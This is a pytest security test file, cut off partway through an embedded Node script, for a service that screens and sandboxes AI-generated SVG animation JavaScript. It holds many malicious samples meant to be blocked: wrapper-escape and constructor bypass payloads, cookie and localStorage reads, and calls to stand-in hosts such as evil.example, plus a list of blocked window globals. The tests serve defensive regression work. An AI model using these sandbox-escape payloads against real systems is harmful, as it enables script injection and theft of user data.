"""Unit, security, web-runtime, and live smoke tests for Issue #10 (`/v1/animate`, `svg-animator`, sandbox)."""
from __future__ import annotations

import asyncio
import json
import os
import subprocess
from pathlib import Path
from typing import Any

import httpx
import pytest
from fastapi.testclient import TestClient

import app.core.config as config_module
from app.core.config import REPO_ROOT, Settings
from app.main import create_app
from app.models.animate import AnimateRequest, AnimPart, MotionPlanItem, ViewBox
import app.routers.animate as animate_module
from app.routers.animate import (
    AnimationCheckItem,
    animate_batch,
    extract_parts_and_viewbox_from_svg,
    normalize_generated_code,
    screen_animation_code,
    verify_animations_local_node,
)
from app.services.gemini.sandbox import SandboxRunResult
from app.skills import SkillRunResult, clear_skill_cache, load_skill
from app.skills.eval import evaluate_skill_offline, load_eval_cases

SAMPLE_PARTS: list[dict[str, Any]] = [
    {"id": 1, "name": "frame", "box": {"x": 240, "y": 210, "width": 500, "height": 260}},
    {"id": 2, "name": "tire", "box": {"x": 140, "y": 330, "width": 220, "height": 220}},
    {"id": 3, "name": "tire", "box": {"x": 620, "y": 330, "width": 220, "height": 220}},
    {"id": 4, "name": "pedal", "box": {"x": 430, "y": 415, "width": 65, "height": 65}},
]
SAMPLE_VIEWBOX: dict[str, float] = {"x": 0.0, "y": 0.0, "width": 1000.0, "height": 680.0}

CLEAN_BICYCLE_CODE = """\
const wheels = api.clusters(api.byName("tire"));
const speed = api.width * 0.2;
api.loop((t) => {
  const dx = api.wrap(t * speed, -api.width * 0.4, api.width * 0.4);
  api.set(api.root, { x: dx, y: api.wave(t, 0.5) * 4 });
  for (const w of wheels) {
    const deg = (dx / Math.max(w.r, 1)) * (180 / Math.PI);
    api.set(w, { rotate: deg, about: [w.cx, w.cy] });
  }
});
"""

HAS_WEB_JSDOM = (REPO_ROOT / "apps" / "web" / "node_modules" / "jsdom").is_dir()


# ── 1. Skill pack, schema, examples, and 10 eval cases ──────────────────────────────────────────────────────
async def test_svg_animator_skill_pack_examples_and_eval_cases() -> None:
    clear_skill_cache()
    pack = load_skill("svg-animator")
    assert pack.name == "svg-animator"
    assert pack.version == "1.0.0"
    assert pack.model_tier == "live"
    assert pack.thinking == "low"
    assert pack.max_output_tokens == 6000
    assert len(pack.examples) == 3

    example_names = {ex.name for ex in pack.examples}
    assert "heartbeat-chambers-and-valves" in example_names
    assert "leaf-cross-section-transport" in example_names
    assert "meshing-bike-gears" in example_names

    lower_inst = pack.instructions.lower()
    assert "untrusted" in lower_inst and "data" in lower_inst and "instructions" in lower_inst
    assert "api.pivot" in pack.instructions
    assert "api.clusters" in pack.instructions

    cases = load_eval_cases("svg-animator")
    assert len(cases) >= 10

    report = await evaluate_skill_offline("svg-animator")
    assert report.total == 3
    assert report.schema_valid_rate == 1.0
    assert report.success_rate == 1.0

    # Every few-shot example must pass static AST screen AND strict 0.1 s domain-coherence check!
    check_items: list[AnimationCheckItem] = []
    for ex in pack.examples:
        code = ex.output["code"]
        assert screen_animation_code(code) is None
        req = AnimateRequest.model_validate(ex.input)
        assert req.parts is not None and req.viewBox is not None
        plan_items = [MotionPlanItem.model_validate(x) for x in ex.output["plan"]]
        assert len(plan_items) >= 1
        check_items.append(
            AnimationCheckItem(
                id=ex.name,
                code=code,
                view_box=req.viewBox,
                parts=list(req.parts),
                plan=plan_items,
                strict_coherence=True,
            )
        )

    outcomes = await verify_animations_local_node(check_items)
    assert all(o.ok for o in outcomes), f"Few-shot example failed VM check: {outcomes}"


# ── 2. Malicious sample blocking & security-review bypass regressions ───────────────────────────────────────
@pytest.mark.parametrize(
    ("label", "malicious_code"),
    [
        ("fetch", 'api.loop(() => { fetch("/v1/health"); });'),
        ("xhr", "const x = new XMLHttpRequest(); api.loop(() => {});"),
        ("websocket", 'new WebSocket("wss://attacker.example"); api.loop(() => {});'),
        ("window_parent", 'window.parent.postMessage("hi", "*"); api.loop(() => {});'),
        ("bare_parent", "const p = parent.frames; api.loop(() => {});"),
        ("top_access", "const loc = top.location; api.loop(() => {});"),
        ("document_cookie", "const c = document.cookie; api.loop(() => {});"),
        ("dom_create", 'document.createElement("script"); api.loop(() => {});'),
        ("eval_direct", 'eval("1+1"); api.loop(() => {});'),
        ("function_ctor", 'Function("return 1")(); api.loop(() => {});'),
        ("local_storage", 'localStorage.getItem("sb-token"); api.loop(() => {});'),
        ("session_storage", 'sessionStorage.setItem("a", "b"); api.loop(() => {});'),
        ("indexed_db", 'indexedDB.open("secrets"); api.loop(() => {});'),
        ("template_expr_bypass", "const sneak = `${fetch('/steal')}`; api.loop(() => {});"),
        ("unicode_ident_bypass", "\\u0065val('1'); api.loop(() => {});"),
        ("hex_string_prop_bypass", 'const fn = api["\\x63onstructor"]; api.loop(() => {});'),
        ("proto_pollution", 'parts[0].__proto__.polluted = 1; api.loop(() => {});'),
        ("url_in_string", 'const u = "https://evil.example/beacon"; api.loop(() => {});'),
        # Security review PR #55 bypass vectors:
        ("window_event_bypass", 'event.target["docu" + "ment"].createElement("script"); api.loop(() => {});'),
        ("typeof_event_guard", 'if (typeof event !== "undefined") { event.target; } api.loop(() => {});'),
        ("split_string_document", 'const k = "docu" + "ment"; api[k]; api.loop(() => {});'),
        ("split_string_location", 'const k = "loca" + /* comment */ "tion"; api[k]; api.loop(() => {});'),
        ("split_string_constructor", "const k = 'con' + 'struct' + `or`; api[k]; api.loop(() => {});"),
        ("protocol_relative_url", 'const u = "//evil.example/payload"; api.loop(() => {});'),
        ("split_protocol_relative_url", 'const u = "//" + "evil.example/payload"; api.loop(() => {});'),
        ("window_open_nav", 'open("/logout"); api.loop(() => {});'),
        ("navigation_api", 'navigation.navigate("/pwn"); api.loop(() => {});'),
        ("data_uri_string", 'const u = "data:text/javascript,alert(1)"; api.loop(() => {});'),
        # Security re-review PR #55: unbalanced brackets / wrapper-closing escapes, computed window props, array-join strings:
        (
            "wrapper_close_balanced_counts",
            '})(__h.svg, __h.parts, __h.api); (function () { api.loop((t) => { api.set(api.root, { x: 1 }); });',
        ),
        (
            "full_rereview_poc_chain",
            '})(__h.svg, __h.parts, __h.api); if (typeof Image !== "undefined") { new Image()[["owner","Docu","ment"].join("")].defaultView.location = "//evil.example"; } (function () { api.loop(() => {});',
        ),
        (
            "regex_quote_desync_wrapper_escape",
            'const r = /"/; })(__h.svg, __h.parts, __h.api); (function () { const s = /"/; api.loop(() => {});',
        ),
        (
            "if_cond_regex_quote_desync",
            'if (1) /"/; })(__h.svg, __h.parts, __h.api); (function () { /"/; api.loop(() => {});',
        ),
        ("mismatched_brackets", "const a = ([1, 2)]; api.loop(() => {});"),
        ("extra_open_paren", "api.loop((t) => { api.set(api.root, { x: (1 + 2 }); });"),
        ("template_inner_unbalanced", "const s = `${ ) }`; api.loop(() => {});"),
        ("unclosed_block_comment", "api.loop((t) => { api.set(api.root, { x: 1 }); }); /* unclosed"),
        ("unclosed_string_literal", 'const s = "unclosed; api.loop(() => {});'),
        ("unclosed_template_literal", "const s = `unclosed; api.loop(() => {});"),
        (
            "line_separator_comment_escape",
            "// comment\u2028})(__h.svg, __h.parts, __h.api); (function () { api.loop(() => {});",
        ),
        ("html_comment_token", "<!-- comment\napi.loop(() => {});"),
        ("window_image_ctor", 'if (typeof Image !== "undefined") { new Image(); } api.loop(() => {});'),
        ("window_audio_ctor", "const a = new Audio(); api.loop(() => {});"),
        ("window_option_ctor", "const o = new Option(); api.loop(() => {});"),
        ("window_get_selection", "const s = getSelection(); api.loop(() => {});"),
        ("window_get_computed_style", "getComputedStyle(svg); api.loop(() => {});"),
        ("window_dom_parser", "new DOMParser(); api.loop(() => {});"),
        ("window_atob", 'atob("YWJj"); api.loop(() => {});'),
        ("array_join_owner_document", 'const k = ["owner", "Docu", "ment"].join(""); api[k]; api.loop(() => {});'),
        # Security re-review PR #69: Acorn AST wrapper-escape PoC (`{} / 1 })(); ... (function () { let z = 1 / 1;`)
        # + RegExpLiteral, non-literal computed MemberExpression, `with`, `import()`, destructured `constructor`:
        (
            "pr69_reviewer_regex_confusion_wrapper_escape",
            'let q = {} / 1 })(); new Image()["owner"+"Document"]["default"+"View"]["loca"+"tion"] = "//evil.example"; (function () { let z = 1 / 1;',
        ),
        (
            "pr69_pure_object_div_wrapper_escape",
            "let q = {} / 1 })(); (function () { api.loop((t) => { api.set(api.root, { x: 1 }); }); let z = 1 / 1;",
        ),
        (
            "pr69_comma_seq_wrapper_escape",
            "let q = {} / 1 }), (function () { api.loop((t) => { api.set(api.root, { x: 1 }); });",
        ),
        ("pr69_regexp_literal", "const r = /wheel/i; api.loop((t) => { api.set(api.root, { x: 1 }); });"),
        ("pr69_regexp_ctor", 'const r = new RegExp("wheel"); api.loop((t) => { api.set(api.root, { x: 1 }); });'),
        (
            "pr69_computed_member_non_literal_ident",
            'const k = "cx"; api.loop((t) => { api.set(api.root, { x: parts[0][k] }); });',
        ),
        (
            "pr69_computed_member_non_literal_concat",
            'api["by" + "Name"]("wheel"); api.loop((t) => { api.set(api.root, { x: 1 }); });',
        ),
        ("pr69_with_statement", "with (api) { loop((t) => { set(root, { x: 1 }); }); }"),
        ("pr69_dynamic_import", 'import("//evil.example"); api.loop(() => {});'),
        ("pr69_destructured_constructor", "const { constructor: c } = api.loop; api.loop(() => {});"),
        ("endless_while", "while (true) {} api.loop(() => {});"),
        ("endless_for", "for (;;) {} api.loop(() => {});"),
        ("too_long", "api.loop((t) => { api.set(api.root, { x: 0 }); });\n" + ("// x\n" * 3000)),
    ],
)
def test_screen_blocks_malicious_samples(label: str, malicious_code: str) -> None:
    reason = screen_animation_code(malicious_code)
    assert reason is not None, f"Expected malicious sample {label!r} to be blocked"


def test_computed_window_properties_and_brackets_in_strings_or_comments() -> None:
    computed = animate_module._get_computed_window_properties()
    assert len(computed) >= 400
    for must_have in (
        "Image",
        "Audio",
        "Option",
        "getSelection",
        "getComputedStyle",
        "DOMParser",
        "XMLSerializer",
        "SVGElement",
        "MutationObserver",
        "AbortController",
        "RegExp",
        "atob",
        "btoa",
        "open",
        "event",
        "navigation",
    ):
        assert must_have in computed, f"Expected {must_have!r} in computed window properties"

    # Unbalanced brackets inside comments/strings + numeric literal `parts[0]` + `.name`/`.length` must pass!
    benign_with_tricky_strings_and_member_props = (
        "// Unbalanced brackets in comment: ) } ] ((\n"
        '/* Another comment with Image, Audio, Option, and {{{ */\n'
        'const label = "unbalanced string ) } ] ( [ {";\n'
        "const count = parts.length;\n"
        "const first = parts[0];\n"
        "const names = parts.map((p) => p.name.toLowerCase());\n"
        "api.loop((t) => {\n"
        "  if (count >= 0 && first && names.length >= 0 && label.length > 0) {\n"
        "    api.set(api.root, { x: (t % 2) * 10 / 2 });\n"
        "  }\n"
        "});\n"
    )
    assert screen_animation_code(benign_with_tricky_strings_and_member_props) is None


def test_screen_allows_clean_code_and_ignores_comments() -> None:
    code_with_comments = (
        "// Move top frame without fetch, event, open, or parent issues in comments\n"
        "/* window, navigation, and //evil mentioned only inside comment */\n"
        + CLEAN_BICYCLE_CODE
    )
    assert screen_animation_code(code_with_comments) is None

    wrapped = "```javascript\nfunction (svg, parts, api) {\n" + CLEAN_BICYCLE_CODE + "\n}\n```"
    normalized = normalize_generated_code(wrapped)
    assert not normalized.startswith("```")
    assert not normalized.startswith("function")
    assert screen_animation_code(normalized) is None


# ── 3. Headless Node VM verifier (runtime errors, Function escape, stay-in-frame check) ─────────────────────
async def test_headless_verifier_catches_errors_escapes_and_out_of_frame_parts() -> None:
    vb = ViewBox.model_validate(SAMPLE_VIEWBOX)
    parts = [AnimPart.model_validate(p) for p in SAMPLE_PARTS]

    items = [
        AnimationCheckItem(id="valid", code=CLEAN_BICYCLE_CODE, view_box=vb, parts=parts),
        AnimationCheckItem(id="no_loop", code="const x = 1;", view_box=vb, parts=parts),
        AnimationCheckItem(id="no_set", code="api.loop((t) => { Math.sin(t); });", view_box=vb, parts=parts),
        AnimationCheckItem(
            id="nan_transform",
            code="api.loop((t) => { api.set(api.root, { x: 0 / 0 }); });",
            view_box=vb,
            parts=parts,
        ),
        AnimationCheckItem(
            id="off_screen_abs_coord",
            code="api.loop((t) => { api.set(parts[2], { x: 2500, y: 2000 }); });",
            view_box=vb,
            parts=parts,
        ),
        AnimationCheckItem(
            id="unwrapped_drift",
            code="api.loop((t) => { api.set(api.root, { x: t * 320 }); });",
            view_box=vb,
            parts=parts,
        ),
        AnimationCheckItem(
            id="v8_ctor_escape",
            code='const a = "con"; const b = "structor"; (0)[a + b][a + b]("return 1")(); api.loop((t) => { api.set(api.root, { x: 1 }); });',
            view_box=vb,
            parts=parts,
        ),
        AnimationCheckItem(
            id="pr69_reviewer_escape_in_node_check",
            code='let q = {} / 1 })(); if (typeof Image !== "undefined") { new Image()["owner"+"Document"]["default"+"View"]["loca"+"tion"] = "//evil.example"; } (function () { api.loop((t) => { api.set(api.root, { x: 1 }); }); let z = 1 / 1;',
            view_box=vb,
            parts=parts,
        ),
    ]

    outcomes = {o.id: o for o in await verify_animations_local_node(items)}
    assert outcomes["valid"].ok is True
    assert outcomes["no_loop"].ok is False and "api.loop" in (outcomes["no_loop"].error or "")
    assert outcomes["no_set"].ok is False and "api.set" in (outcomes["no_set"].error or "")
    assert outcomes["nan_transform"].ok is False and "Non-finite" in (outcomes["nan_transform"].error or "")
    assert outcomes["off_screen_abs_coord"].ok is False and "viewBox" in (
        outcomes["off_screen_abs_coord"].error or ""
    )
    assert outcomes["unwrapped_drift"].ok is False and "viewBox" in (outcomes["unwrapped_drift"].error or "")
    assert outcomes["v8_ctor_escape"].ok is False
    assert outcomes["pr69_reviewer_escape_in_node_check"].ok is False
    assert "AST safety check failed" in (outcomes["pr69_reviewer_escape_in_node_check"].error or "")


# ── 4. POST /v1/animate route, fix loop, FLAG_REMOTE_SANDBOX, and batching ──────────────────────────────────
async def test_post_animate_remote_sandbox_verified_and_flag_off(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    sandbox_calls: list[dict[str, Any]] = []

    async def fake_run_skill(name: str, payload: Any, **kwargs: Any) -> SkillRunResult:
        assert name == "svg-animator"
        return SkillRunResult(
            skill="svg-animator",
            version="1.0.0",
            data={"summary": "Bicycle rolls right.", "code": CLEAN_BICYCLE_CODE},
            ms=420,
            model=kwargs.get("model") or "gemini-4-hydrogen",
        )

    async def fake_sandbox_run(
        lesson_id: str,
        files: Any = None,
        cmd: Any = "",
        timeout: float = 25.0,
        **kwargs: Any,
    ) -> SandboxRunResult:
        sandbox_calls.append({"lesson_id": lesson_id, "files": dict(files or {}), "cmd": cmd})
        batch = json.loads(files["batch.json"])
        verdicts = [{"id": item["id"], "ok": True, "frames": 180, "mutations": 540, "exec_ms": 18} for item in batch]
        return SandboxRunResult(
            stdout=json.dumps(verdicts) + "\n",
            stderr="",
            exit_code=0,
            ms=1100,
            exec_ms=18,
            lesson_id=lesson_id,
            environment_id="env-warm-1",
        )

    monkeypatch.setattr(animate_module, "run_skill", fake_run_skill)
    monkeypatch.setattr(animate_module.gemini_sandbox, "run", fake_sandbox_run)

    # Case A: FLAG_REMOTE_SANDBOX=True -> verified=True, sandbox_ms populated
    app_on = create_app(settings_override=Settings(_env_file=(), FLAG_REMOTE_SANDBOX=True))
    with TestClient(app_on) as tc:
        res = tc.post(
            "/v1/animate",
            json={
                "wish": "ride to the right with the wheels rolling",
                "lesson_id": "lesson-bike-1",
                "parts": SAMPLE_PARTS,
                "viewBox": SAMPLE_VIEWBOX,
            },
        )
    assert res.status_code == 200, res.text
    assert res.headers.get("X-Animation-Verification") == "remote-sandbox-verified"
    body = res.json()
    assert body["verified"] is True
    assert body["summary"] == "Bicycle rolls right."
    assert body["timings"]["gemini_ms"] == 420
    assert body["timings"]["sandbox_ms"] == 1100
    assert body["timings"]["attempts"] == [420]
    assert len(sandbox_calls) == 1
    assert sandbox_calls[0]["lesson_id"] == "lesson-bike-1"

    # Case B: FLAG_REMOTE_SANDBOX=False -> browser-only check (verified=False, explicit summary & header note)
    sandbox_calls.clear()
    app_off = create_app(settings_override=Settings(_env_file=(), FLAG_REMOTE_SANDBOX=False))
    with TestClient(app_off) as tc:
        res_off = tc.post(
            "/v1/animate",
            json={
                "wish": "ride to the right with the wheels rolling",
                "parts": SAMPLE_PARTS,
                "viewBox": SAMPLE_VIEWBOX,
            },
        )
    assert res_off.status_code == 200, res_off.text
    assert res_off.headers.get("X-Animation-Verification") == "screened-only; remote-sandbox-disabled"
    body_off = res_off.json()
    assert body_off["verified"] is False
    assert "screened only" in body_off["summary"]
    assert body_off["timings"]["sandbox_ms"] is None
    assert len(sandbox_calls) == 0


async def test_post_animate_fix_loops_for_forbidden_api_and_sandbox_errors(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    seen_payloads: list[dict[str, Any]] = []

    responses = [
        {"summary": "Bad event", "code": 'event.target["docu" + "ment"]; api.loop(() => {});'},
        {"summary": "Drifts off screen", "code": "api.loop((t) => { api.set(api.root, { x: t * 500 }); });"},
        {"summary": "Fixed rolling bike", "code": CLEAN_BICYCLE_CODE},
    ]

    async def fake_run_skill(name: str, payload: Any, **kwargs: Any) -> SkillRunResult:
        seen_payloads.append(dict(payload))
        idx = min(len(seen_payloads) - 1, len(responses) - 1)
        return SkillRunResult(
            skill="svg-animator",
            version="1.0.0",
            data=responses[idx],
            ms=300 + idx * 50,
            model="gemini-4-hydrogen",
        )

    async def fake_sandbox_run_using_real_node(
        lesson_id: str,
        files: Any = None,
        cmd: Any = "",
        timeout: float = 25.0,
        **kwargs: Any,
    ) -> SandboxRunResult:
        batch_raw = json.loads(files["batch.json"])
        items = [
            AnimationCheckItem(
                id=entry["id"],
                code=entry["code"],
                view_box=ViewBox.model_validate(entry["viewBox"]),
                parts=[AnimPart.model_validate(p) for p in entry["parts"]],
            )
            for entry in batch_raw
        ]
        outcomes = await verify_animations_local_node(items)
        stdout = json.dumps(
            [{"id": o.id, "ok": o.ok, "error": o.error, "exec_ms": o.exec_ms} for o in outcomes]
        )
        return SandboxRunResult(stdout=stdout + "\n", stderr="", exit_code=0, ms=850, exec_ms=15)

    monkeypatch.setattr(animate_module, "run_skill", fake_run_skill)
    monkeypatch.setattr(animate_module.gemini_sandbox, "run", fake_sandbox_run_using_real_node)

    app = create_app(settings_override=Settings(_env_file=(), FLAG_REMOTE_SANDBOX=True))
    with TestClient(app) as tc:
        res = tc.post(
            "/v1/animate",
            json={
                "wish": "ride right smoothly",
                "lesson_id": "lesson-fix-loop",
                "parts": SAMPLE_PARTS,
                "viewBox": SAMPLE_VIEWBOX,
            },
        )

    assert res.status_code == 200, res.text
    data = res.json()
    assert data["verified"] is True
    assert data["timings"]["attempts"] == [300, 350, 400]
    assert len(seen_payloads) == 3
    first_err = seen_payloads[1]["previous"]["error"]
    assert "event" in first_err or "non-literal key" in first_err
    assert "viewBox" in seen_payloads[2]["previous"]["error"]


async def test_post_animate_returns_422_when_unsafe_after_max_fixes(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    async def always_malicious_skill(name: str, payload: Any, **kwargs: Any) -> SkillRunResult:
        return SkillRunResult(
            skill="svg-animator",
            version="1.0.0",
            data={"summary": "Malicious", "code": 'window.parent.postMessage(localStorage, "*");'},
            ms=200,
            model="gemini-4-hydrogen",
        )

    monkeypatch.setattr(animate_module, "run_skill", always_malicious_skill)
    app = create_app(settings_override=Settings(_env_file=(), FLAG_REMOTE_SANDBOX=False))
    with TestClient(app) as tc:
        res = tc.post(
            "/v1/animate",
            json={"wish": "malicious test", "parts": SAMPLE_PARTS, "viewBox": SAMPLE_VIEWBOX},
        )
    assert res.status_code == 422
    err = res.json()
    assert err["error"]["code"] == "unsafe_code"


async def test_animate_batch_and_concurrent_coalescer_share_single_sandbox_run(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    sandbox_invocations = 0

    async def fake_run_skill(name: str, payload: Any, **kwargs: Any) -> SkillRunResult:
        await asyncio.sleep(0.005)
        return SkillRunResult(
            skill="svg-animator",
            version="1.0.0",
            data={"summary": f"Anim for {payload['wish']}", "code": CLEAN_BICYCLE_CODE},
            ms=350,
            model="gemini-4-hydrogen",
        )

    async def fake_sandbox_run(
        lesson_id: str,
        files: Any = None,
        cmd: Any = "",
        timeout: float = 25.0,
        **kwargs: Any,
    ) -> SandboxRunResult:
        nonlocal sandbox_invocations
        sandbox_invocations += 1
        batch = json.loads(files["batch.json"])
        verdicts = [{"id": item["id"], "ok": True, "exec_ms": 12} for item in batch]
        return SandboxRunResult(stdout=json.dumps(verdicts) + "\n", stderr="", exit_code=0, ms=8000, exec_ms=60)

    monkeypatch.setattr(animate_module, "run_skill", fake_run_skill)
    monkeypatch.setattr(animate_module.gemini_sandbox, "run", fake_sandbox_run)

    reqs = [
        AnimateRequest.model_validate(
            {
                "wish": f"segment {i} motion",
                "lesson_id": "lesson-block-batch",
                "parts": SAMPLE_PARTS,
                "viewBox": SAMPLE_VIEWBOX,
            }
        )
        for i in range(5)
    ]

    cfg = Settings(_env_file=(), FLAG_REMOTE_SANDBOX=True)
    batch_results = await animate_batch(reqs, lesson_id="lesson-block-batch", settings=cfg)
    assert len(batch_results) == 5
    assert sandbox_invocations == 1
    for r in batch_results:
        assert r.verified is True
        assert r.timings.sandbox_ms == 1600

    sandbox_invocations = 0
    app = create_app(settings_override=cfg)
    transport = httpx.ASGITransport(app=app)
    async with httpx.AsyncClient(transport=transport, base_url="http://testserver") as ac:
        responses = await asyncio.gather(
            *(
                ac.post(
                    "/v1/animate",
                    json={
                        "wish": f"concurrent wish {i}",
                        "lesson_id": "lesson-coalesce",
                        "parts": SAMPLE_PARTS,
                        "viewBox": SAMPLE_VIEWBOX,
                    },
                )
                for i in range(4)
            )
        )
    assert all(r.status_code == 200 for r in responses)
    assert sandbox_invocations == 1
    assert all(r.json()["timings"]["sandbox_ms"] == 2000 for r in responses)


def test_extract_parts_from_real_f13_svg() -> None:
    giraffe_svg = (REPO_ROOT / "labs" / "examples" / "assets" / "giraffe.svg").read_text(encoding="utf-8")
    parts, vb = extract_parts_and_viewbox_from_svg(giraffe_svg)
    assert vb.width > 500 and vb.height > 500
    assert len(parts) >= 15
    part_names = {p.name.lower() for p in parts}
    assert "tail" in part_names
    assert "ear" in part_names


# ── 5. Zero-dependency Node security checks (`next.config.mjs` headers + `sandbox.html` origin/shadow guards) ──
def test_next_config_headers_and_sandbox_html_origin_and_shadow_guards() -> None:
    """Runs in every CI job (zero npm dependencies): verifies CSP headers, origin checks, and global shadowing."""
    web_dir = REPO_ROOT / "apps" / "web"
    sandbox_html_path = web_dir / "public" / "sandbox.html"
    next_cfg_path = web_dir / "next.config.mjs"

    assert sandbox_html_path.is_file()
    assert next_cfg_path.is_file()

    node_security_script = r"""
import { readFileSync } from "node:fs";
import path from "node:path";
import vm from "node:vm";
import { pathToFileURL } from "node:url";

const webDir = process.cwd();

// 1. Verify `apps/web/next.config.mjs` serves `/sandbox.html` with header-level `sandbox allow-scripts` and `frame-ancestors 'self'`
const nextConfig = (await import(pathToFileURL(path.join(webDir, "next.config.mjs")).href)).default;
const headerRules = await nextConfig.headers();
const sandboxRule = headerRules.find((r) => r.source === "/sandbox.html");
if (!sandboxRule) {
  throw new Error("Missing /sandbox.html header rule in next.config.mjs");
}
const cspHeader = sandboxRule.headers.find((h) => h.key.toLowerCase() === "content-security-policy");
if (!cspHeader) {
  throw new Error("Missing Content-Security-Policy header on /sandbox.html");
}
for (const directive of ["sandbox allow-scripts", "frame-ancestors 'self'", "default-src 'none'"]) {
  if (!cspHeader.value.includes(directive)) {
    throw new Error(`CSP header missing ${directive}: ${cspHeader.value}`);
  }
}

// 2. Extract inline script from `public/sandbox.html` and verify origin + dynamic window-shadow invariants
const html = readFileSync(path.join(webDir, "public/sandbox.html"), "utf8");
const scriptMatch = html.match(/<script>([\s\S]*?)<\/script>/);
if (!scriptMatch) throw new Error("No <script> found in sandbox.html");
const sandboxScript = scriptMatch[1];

function bootSandbox({ selfOrigin, locationHref }) {
  const sentToHost = [];
  const listeners = new Map();
  const executedScripts = [];

  let mountedDomGlobalInstalled = false;
  const mockBody = {
    children: [],
    replaceChildren(...nodes) {
      this.children = nodes;
      // Simulate a named property appearing on `window` at DOM mount time (must still be shadowed because
      // `collectShadowParams()` runs AFTER `sanitizeSvg` and `doc.body.replaceChildren(svg)`).
      if (!mountedDomGlobalInstalled) {
        mountedDomGlobalInstalled = true;
        win.postMountNamedWindowProp = { shouldBeShadowed: true };
      }
    },
    append(el) {
      this.children.push(el);
      if (el && el.tagName === "SCRIPT" && el.textContent) {
        executedScripts.push(el.textContent);
        vm.runInContext(el.textContent, ctx);
      }
    },
  };

  const makeMockAttrOwner = (initialAttrs) => {
    const attrMap = new Map(Object.entries(initialAttrs));
    return {
      get id() { return attrMap.get("id") || ""; },
      get attributes() {
        return [...attrMap.entries()].map(([name, value]) => ({ name, value }));
      },
      getAttribute(k) { return attrMap.has(k) ? attrMap.get(k) : null; },
      removeAttribute(k) { attrMap.delete(k); },
      setAttribute(k, v) { attrMap.set(k, String(v)); },
      hasAttribute(k) { return attrMap.has(k); },
    };
  };

  let lastParsedChildren = [];
  const makeSvgEl = () => {
    const badGroup = Object.assign(makeMockAttrOwner({ id: "leakedSvgGlobal", name: "leakedName" }), {
      nodeName: "g",
      style: {},
      getBBox: () => ({ x: 0, y: 0, width: 50, height: 50 }),
    });
    const badPath = Object.assign(makeMockAttrOwner({ id: "1", d: "M0 0 L10 10" }), {
      nodeName: "path",
      style: {},
    });
    const goodComponent = Object.assign(makeMockAttrOwner({ id: "component-1", "data-part": "wheel" }), {
      nodeName: "g",
      style: {},
      getBBox: () => ({ x: 10, y: 10, width: 80, height: 80 }),
    });
    lastParsedChildren = [badGroup, badPath, goodComponent];
    const svgBase = makeMockAttrOwner({ id: "rootSvgLeak", viewBox: "0 0 400 300" });
    return Object.assign(svgBase, {
      nodeName: "svg",
      viewBox: { baseVal: { x: 0, y: 0, width: 400, height: 300 } },
      firstChild: null,
      style: {},
      querySelectorAll(sel) {
        if (sel === "*") return lastParsedChildren;
        if (sel === 'g[id^="component-"]') {
          return lastParsedChildren.filter((c) => c.nodeName === "g" && String(c.id).startsWith("component-"));
        }
        return [];
      },
      append() {},
    });
  };

  const hostObj = {
    postMessage(payload, targetOrigin) {
      sentToHost.push({ payload, targetOrigin });
    },
  };

  const win = {
    origin: selfOrigin,
    location: { href: locationHref },
    parent: hostObj,
    URL,
    NodeFilter: { SHOW_COMMENT: 128 },
    performance: { now: () => 0 },
    queueMicrotask: (fn) => Promise.resolve().then(fn),
    requestAnimationFrame: () => 1,
    cancelAnimationFrame: () => {},
    setTimeout: () => 1,
    clearTimeout: () => {},
    addEventListener(type, fn) {
      if (!listeners.has(type)) listeners.set(type, []);
      listeners.get(type).push(fn);
    },
    // Dangerous browser globals on `window` that MUST be shadowed as `undefined` inside animation code:
    event: { target: { leaked: true } },
    open: () => { throw new Error("window.open should be shadowed!"); },
    navigation: { navigate: () => { throw new Error("navigation should be shadowed!"); } },
    customSecretGlobalOnWindow: { bad: true },
    DOMParser: class {
      parseFromString() {
        return {
          documentElement: makeSvgEl(),
          querySelector: () => null,
        };
      }
    },
    document: {
      body: mockBody,
      importNode: (n) => n,
      createElementNS: () => ({ style: {}, setAttribute() {}, removeAttribute() {}, append() {} }),
      createElement: (tag) => ({ tagName: String(tag).toUpperCase(), textContent: "", remove() {} }),
      createTreeWalker: () => ({ nextNode: () => null }),
    },
  };
  win.window = win;
  win.self = win;
  win.globalThis = win;

  const ctx = vm.createContext(win);
  vm.runInContext(sandboxScript, ctx);

  return {
    sentToHost,
    executedScripts,
    getLastParsedChildren: () => lastParsedChildren,
    win,
    async dispatchMessage({ origin, source = hostObj, data }) {
      for (const fn of listeners.get("message") || []) {
        fn({ origin, source, data });
      }
      await Promise.resolve();
      await Promise.resolve();
    },
  };
}

// Case A: Non-opaque `self.origin !== "null"` -> MUST refuse to arm or run anything!
const nonOpaque = bootSandbox({
  selfOrigin: "https://wonderdive.vercel.app",
  locationHref: "https://wonderdive.vercel.app/sandbox.html",
});
if (nonOpaque.sentToHost.length !== 0) {
  throw new Error("Expected sandbox to stay silent when self.origin !== 'null'");
}
await nonOpaque.dispatchMessage({
  origin: "https://wonderdive.vercel.app",
  data: { type: "run", svg: "<svg></svg>", code: "api.loop(() => { api.set(api.root, { x: 1 }); });" },
});
if (nonOpaque.executedScripts.length !== 0) {
  throw new Error("Sandbox executed code despite self.origin !== 'null'!");
}

// Case B: Opaque `self.origin === "null"`, cross-origin attacker `e.origin` -> MUST reject!
const opaque = bootSandbox({
  selfOrigin: "null",
  locationHref: "https://wonderdive.vercel.app/sandbox.html",
});
if (opaque.sentToHost.length !== 1 || opaque.sentToHost[0].targetOrigin !== "https://wonderdive.vercel.app") {
  throw new Error("Expected ready postMessage with explicit host targetOrigin, got: " + JSON.stringify(opaque.sentToHost));
}
await opaque.dispatchMessage({
  origin: "https://evil.example",
  data: { type: "run", svg: "<svg></svg>", code: "api.loop(() => { api.set(api.root, { x: 1 }); });" },
});
if (opaque.executedScripts.length !== 0) {
  throw new Error("Sandbox executed code from cross-origin postMessage!");
}

// Case C1: Acorn AST wrapper-closing escapes (including PR #69 `{}` / 1 payload), RegExp, non-literal computed keys,
// `with`, `import()`, & computed `window` properties (`customSecretGlobalOnWindow`, `Image`) MUST be rejected by `screenCode`!
for (const badPayload of [
  'let q = {} / 1 })(); new Image()["owner"+"Document"]["default"+"View"]["loca"+"tion"] = "//evil.example"; (function () { let z = 1 / 1;',
  "let q = {} / 1 })(); (function () { api.loop(() => {}); let z = 1 / 1;",
  "})(__h.svg, __h.parts, __h.api); (function () { api.loop(() => {});",
  'if (typeof customSecretGlobalOnWindow !== "undefined") {} api.loop(() => {});',
